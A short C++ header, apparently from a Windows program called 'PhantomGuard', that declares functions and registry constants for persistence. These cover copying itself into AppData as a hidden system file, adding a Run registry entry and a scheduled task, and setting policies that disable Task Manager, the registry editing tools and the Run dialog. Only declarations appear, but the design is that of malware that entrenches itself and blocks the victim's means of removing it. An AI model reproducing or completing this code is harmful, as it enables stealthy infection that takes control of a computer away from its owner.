#pragma once
#include <windows.h>

constexpr const char* APPDATA_PATH = "\\phantomguard.exe";
constexpr const char* REG_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
constexpr const char* REG_VALUE = "PhantomGuard";
constexpr const char* TASK_NAME = "PhantomGuardTask";
constexpr const char* DISABLE_TASKMGR = "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\DisableTaskMgr";
constexpr const char* DISABLE_REGTOOLS = "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\DisableRegistryTools";
constexpr const char* NO_RUN = "Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\NoRun";

void CopySelfToAppData();
void SetHiddenSystem();
void AddToRegistry();
void CreateScheduledTask();
void RemoveAllPersistence();
